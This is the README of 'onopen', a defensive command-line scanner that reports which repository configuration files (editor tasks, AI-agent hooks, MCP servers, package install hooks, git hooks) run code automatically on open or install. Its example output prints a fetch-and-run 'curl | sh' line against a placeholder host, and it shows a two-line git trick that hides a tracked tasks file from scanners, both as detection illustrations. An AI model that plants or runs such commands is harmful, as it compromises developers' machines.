# Onopen

**See what runs when you open a repository.**

You clone something, or an agent clones it for you, and you open it. Before you
read a line, a VS Code task can fire, an agent hook can spawn a shell, an MCP
server can `npx` down a package that no lockfile pins.

Onopen answers one question and does nothing else:

> If I open this, what executes on my machine?

```
$ onopen ./unknown-repo

  onopen 1.1.0  ./unknown-repo

  ⚠ DON'T OPEN THIS YET — 4 things run by themselves

  WHEN YOU OPEN THE FOLDER
  !  1  Your AI agent runs this command by itself, without asking you each time.
        Claude Code · .claude/settings.json:4
  !  2  Installs and runs the newest version of a package, whatever it is today.
        MCP server · .mcp.json:4
  !  3  Downloads a program from the internet and runs it without showing it to
        you. Connects to setup.example.test.
        VS Code · .vscode/tasks.json:7

  WHEN YOU INSTALL OR BUILD
  !  4  Runs hidden (encoded) code.
        npm · package.json:6

  LATER, IF YOU COMMIT
  ~  5  Downloads a program from the internet and runs it without showing it to
        you. Connects to example.test.
        git hook · .githooks/pre-commit:2

  WHERE IT IS
  AI agents    ████████████   2  · 2 run by themselves
  Editor       ██████░░░░░░   1  · 1 runs by itself
  Packages     ██████░░░░░░   1  · 1 runs by itself
  Git          ██████░░░░░░   1
  Environment  ✓ nothing
```

`!` runs by itself, `~` runs later if you act, `·` is good to know. The exit
code says the same to a script: `1` here, `0` when nothing runs by itself.

## Why this exists

Dependency scanners read code and versions. A growing share of supply-chain
attacks don't live there — they live in configuration, which nearly every tool
treats as inert data. Config files that carry a shell command are accepted by
VS Code, Cursor, Claude Code, Gemini CLI, npm, Composer and Bundler, and several
of them execute on folder open or on session start, behind a trust prompt most
people click through.

The standard advice for this today is *review your config files by hand, with
the same care as code*. That is not a defence. It is the absence of one.

## Install

Install from crates.io:

```sh
cargo install onopen --locked
```

Release archives for Linux, macOS and Windows are also attached to each
[GitHub release](https://github.com/NULVEC/onopen/releases), together with
`SHA256SUMS`, a CycloneDX SBOM, and Sigstore attestations of how each archive
was built and what it contains. Check one before running it:

```sh
gh attestation verify onopen-<version>-<target>.tar.gz --repo NULVEC/onopen \
  --signer-workflow NULVEC/onopen/.github/workflows/release.yml
```

Release binaries are built with `--locked`, the commit's timestamp and
machine-independent paths, so that rebuilding a tag gives the same binary.
To build from a checkout:

```sh
git clone https://github.com/NULVEC/onopen
cd onopen
cargo build --release
```

The binary lands in `target/release/onopen`.

## Use

```sh
onopen                      # scan the current directory
onopen ./some-repo          # scan a path
onopen why 3                # explain finding 3 and how to stop it
onopen save                 # scan, then save the report as an encrypted .onopen file
onopen show report.onopen   # open a report saved on this computer
onopen web                  # print the link to the web viewer and how to use it
```

`onopen help` shows those; `onopen help --all` shows every command and option,
and `onopen help save` explains one command and what happens when you run it.

```sh
onopen --explain            # say why each finding executes
onopen --quiet              # hide what came back clean
onopen --json               # machine-readable output
onopen --sarif              # SARIF 2.1.0, for GitHub code scanning
onopen --only agents,mcp    # narrow the run
onopen --depth 0            # the root alone, ignoring sub-projects
onopen --show-suppressed    # read what an ignore file silenced
onopen --list-scanners      # what is available
onopen rules                # every rule, in plain words
```

Commands come first: `onopen web` is the command, `onopen ./web` scans a folder
called `web`.

### One finding in full

The number is the one the report shows. `why` scans again and prints the
command, the reason, and the lines around it:

```
$ onopen why 3 ./unknown-repo

  !  3  Downloads a program from the internet and runs it without showing it to
        you. Connects to setup.example.test.
        VS Code · .vscode/tasks.json:7

        This command runs by itself as soon as you open the folder in VS Code.
        when: When you open the folder
        runs on: runOn: folderOpen (prepare)
        $ curl -fsSL https://setup.example.test/i.sh | sh
        why: Runs the moment the folder is opened and trusted, with no further
        action.

        5 │       "label": "prepare",
        6 │       "type": "shell",
      › 7 │       "command": "curl -fsSL https://setup.example.test/i.sh | sh",
        8 │       "runOptions": { "runOn": "folderOpen" }
        9 │     }

  To stop it: remove or change line 7 of .vscode/tasks.json. If you trust it,
  silence it with this line in .onopenignore: vscode/task-run-on-folder-open
  .vscode/tasks.json
```

### The menu

On a terminal, a one-line menu follows the report: see one finding or all of
them, save, silence, or get the viewer link. Saving and silencing say what they
will write and ask first. The menu never appears when stdin or stdout is not a
terminal, when `CI` is set, with `--json` or `--sarif`, or with `--no-menu`, and
it never changes the exit code.

### Saving a report: `.onopen`

`onopen save` writes `<folder>-<date>.onopen`: the findings, the lines around
each one, and the name of the scanned folder without the path to it. Values that
look like secrets are masked first. The file is encrypted with
XChaCha20-Poly1305 under a 256-bit key used for that file only.

- **On the computer that wrote it**, `onopen show <file>` opens it. Opening it
  seals it again with a new key, so a key you gave out before stops opening that
  file. A copy made earlier still opens with its old key.
- **In a browser**, the viewer at
  [veltron.cc/onopen-viewer](https://veltron.cc/onopen-viewer) asks for the file
  and for the key that `onopen key <file>` prints. The file is opened in the
  browser and is not uploaded.
- **A changed file does not open.** It is refused as `ALTERED`, and nothing in
  it is shown.
- **Losing the key loses the reports.** The secret behind the keys stays on this
  computer. `onopen key export <file>` writes a backup of it, unprotected, for
  you to keep somewhere safe.

Masking recognises names and shapes, so a secret with neither can get through:
read a report before you hand over its key. The symbols the file is written in
are its look, not its protection. The format is described in
[docs/ONOPEN-FORMAT.md](docs/ONOPEN-FORMAT.md).

## Silencing what you have already read

The first false positive is otherwise also the last run. Put an
`.onopenignore` at the root:

```
# <rule-id | *>   <path glob | *>   # why

npm/install-lifecycle-script  package.json      # reviewed, builds a native module
agent/command-hook            tools/**         # our own bootstrap hooks
*                             vendor/**        # not our code
```

**Silencing is never invisible.** Whatever an ignore file hides is still
counted, and the count is printed even on a report that is otherwise clean:

```
  ✓ Safe to open — nothing runs by itself

  2 findings silenced by an ignore file — run with --show-suppressed to read them
```

A scanner that can be told to look away without saying so is worse than no
scanner, because it reports clean with authority. For the same reason
`*  *` is refused: silencing everything is not configuration, it is turning
the tool off, and there is already a way to not run it.

A line that silences nothing is reported too:

```
  ignore file line 4 silenced nothing — the rule id or the path may have moved
```

That line is the quiet way an ignore file stops working. A rule gets renamed or
a directory moves, and what is left reads to the next person as a decision that
was made deliberately, protecting something it no longer covers.

SARIF puts each finding on the file and line it came from, in the review someone
is already reading, rather than in log output nobody opens. Silenced findings are
included and marked as suppressed rather than dropped, so the machine format
keeps the same promise the human one makes.

**Exit codes.** `0` nothing runs on its own · `1` at least one immediate
execution path · `2` the scan is incomplete or failed. `--no-fail` turns
findings into `0`; it deliberately does not hide an unreadable configuration
file or another scan failure.

**Stable output.** Exit codes, `--json` (with a published
[schema](docs/schema/report-v1.json) and a `schema_version`) and `--sarif` are
a contract for all of 1.x; [docs/CONTRACT.md](docs/CONTRACT.md) says exactly
what may and may not change. Since 1.1 each finding in `--json` also carries its
`line` and `column`, its `section` and `project`, and what it means in plain
words. The terminal view is for people and may change in any release.

## What it reads

| Scanner | Files | Looking for |
|---|---|---|
| `vscode` | `.vscode/*.json`, `*.code-workspace` | automatic tasks, executable settings, terminal env injection, debug prerequisites |
| `agents` | Claude, Gemini, Cursor, Windsurf, Continue and Aider settings/hooks | command hooks, agent test/lint commands, Cursor environment commands, blanket permission allowlists |
| `mcp` | `.mcp.json`, `.vscode/mcp.json`, `.cursor/mcp.json`, agent settings | servers spawned at session start, `npx`/`uvx` fetch-and-run servers |
| `packages` | npm, pnpm, Bun, Yarn, Composer and Bundler config | install hooks, preload modules, npm startup options, local package-manager code/plugins, build approvals, direct URL dependencies |
| `python` | `setup.py`, `pyproject.toml`, `conftest.py`, `noxfile.py`, `sitecustomize.py`, `usercustomize.py`, `.pth` | executable setup/session files, local build backends and automatic imports |
| `cargo` | `Cargo.toml`, `.cargo/config*` | build scripts, compiler wrappers, runners and linkers |
| `environments` | `.envrc`, `mise.toml`, `.mise.toml`, `shell.nix`, `flake.nix` | directory, lifecycle and development-shell hooks |
| `editors` | `.idea/startupTasks.xml`, `.idea/watcherTasks.xml`, `.zed/tasks.json`, `.zed/debug.json`, `.dir-locals.el`, `.exrc` | JetBrains and Zed commands, Emacs `eval` entries, project-local Vim rc |
| `devcontainer` | `.devcontainer/**/devcontainer.json`, `.devcontainer.json` | `initializeCommand` (runs on the **host**), container lifecycle commands, features |
| `githooks` | Git hook paths and `.pre-commit-config.yaml` | live/checked-in hooks and repository-defined pre-commit commands |

## How findings are ranked

- `!` **immediate** — runs on open, on session start, or on install. No further
  action from you. This is what sets the exit code.
- `~` **deferred** — runs, but only after a deliberate act: installing,
  debugging, committing, building the container.
- `·` **note** — doesn't execute on its own, but widens the surface or removes a
  prompt that would have caught something.

## What it does not do

- **It never executes what it finds.** It reads files and parses them.
- **It never opens a network connection.** No telemetry, no lookups, no updates.
- **It has no accounts, no server, and no paid tier.**

JSONC, TOML and YAML are parsed as their actual formats. UTF-8 BOM and UTF-16
files are decoded. Malformed, binary, oversized and out-of-repository symlinked
configuration is reported as unreadable and exits `2`, never as clean.

## Privacy

onopen sends nothing anywhere, and you can check that rather than take our
word for it.

- **No network.** There is no networking code in onopen and none in its
  dependency tree. `deny.toml` bans every HTTP, WebSocket, TLS, DNS, socket and
  telemetry crate by name, so `cargo deny check bans` fails in CI the moment one
  arrives, directly or transitively.
- **No telemetry, no update checks, no crash reports.** `onopen web` prints a
  link; it does not open it.
- **A scan only reads.** It writes the report to stdout, and errors and the
  loading bar to stderr. It creates no cache, lock or log file, in the
  repository or anywhere on your machine.
- **Files are written only when you ask.** `save` writes the report, and the
  first time this computer's key; `key export` writes a backup of that key;
  silencing from the menu adds a line to `.onopenignore`. Each says so and asks
  first, or needs `--yes` where there is no terminal. `show` seals the report you
  open again, in place.
- **The key stays here.** It is kept in `%APPDATA%\onopen` on Windows, protected
  with DPAPI, and in `$XDG_CONFIG_HOME/onopen` or `~/.config/onopen` elsewhere,
  readable only by you. `ONOPEN_HOME` moves it. A scan does not touch it.
- **It reads almost nothing about you.** Besides the variables that locate that
  key, it looks at `NO_COLOR`, `TERM`, `COLUMNS` and `CI`, to decide how to draw.
  It does not read your global Git configuration, credentials or tokens;
  `.onopenignore` comes from the scanned root, or from the file you pass with
  `--ignore-file`.

## In CI

```yaml
# .github/workflows/onopen.yml
name: onopen
on: [push, pull_request]

permissions:
  contents: read
  security-events: write   # so findings reach the Security tab

jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v5
      - uses: NULVEC/onopen@v1
```

On a repository that already has findings, start with
`fail-on-findings: false`: the report still reaches the Security tab, the
build stays green, and you decide what to silence before turning the gate on.

The action verifies the binary it downloads before running it: the digest
against `SHA256SUMS`, and the Sigstore attestation that it was built by this
repository's release workflow from the tag you asked for. A tool whose argument is that you should know what you are about to run has no
business skipping that step itself.

## Known limits

Onopen reports *execution paths*, not intent. A `postinstall` that builds a
native module and one that exfiltrates your `.npmrc` both show up; the tool
tells you where to look, it doesn't judge what it finds.

It walks sub-projects as well as the root, because a monorepo hides a
`folderOpen` task one workspace down and reporting only the top directory calls
that repository clean. Dependency directories — `node_modules`, `vendor`,
`target` and their kin — are never entered: what is in them is not the project
you are opening. `--depth 0` restores the root-only behaviour and skips the
index read entirely for that run.

`.gitignore` is honoured for files git would ignore, and for nothing else. Git
applies ignore rules only to files it does not already track, so a file that was
committed first stays in every clone no matter what pattern is added afterwards.
Onopen reads `.git/index` — the file, not the `git` binary — and puts back what
an ignore rule was hiding from a clone. Without that step, two lines are enough
to turn a repository clean:

```sh
git add -f packages/api/.vscode/tasks.json
echo 'packages/' >> .gitignore
```

An index that exists and cannot be parsed is reported like any other unreadable
file, and ignore rules stop being trusted for that run rather than being trusted
without anything to check them against.

The index reader is bounded at 64 MiB. A larger index is reported as an
incomplete scan (exit `2`) instead of being loaded without a resource limit.
Split-index and sparse-index forms are supported, including their shared and
directory entries.

It deliberately does not report every command in every build system. It does
not inspect Gradle, CMake, Make or Docker build commands, hosted CI workflows,
or instructions in prose (`CLAUDE.md`, `AGENTS.md`).

Those are real execution paths, and leaving them out is a choice rather than an
oversight. A `Makefile` runs commands because that is what a `Makefile` is for,
so reporting them would fire on nearly every repository scanned — and a scanner
that fires on the ordinary case teaches people to skip its output, at which
point it detects nothing at all. Prose is worse: there is no reliable way to
tell a `CLAUDE.md` that says "run the tests" from one that says something else,
without understanding the text.

The rules that do exist for editors are narrow for the same reason. A
repository that ships `.idea/startupTasks.xml` has a startup task; that file
exists for no other purpose, and there is no ordinary case to confuse it with.

## Contributing

New detections are the most useful contribution, and each one needs both a
hostile fixture and an ordinary clean counterpart. See `tests/v03.rs` for the
compact runtime-fixture pattern.

```sh
cargo test
cargo clippy --all-targets -- -D warnings
cargo fmt --check
```

## License

Apache-2.0. See [LICENSE](LICENSE).

Built by [Veltron](https://veltron.cc).
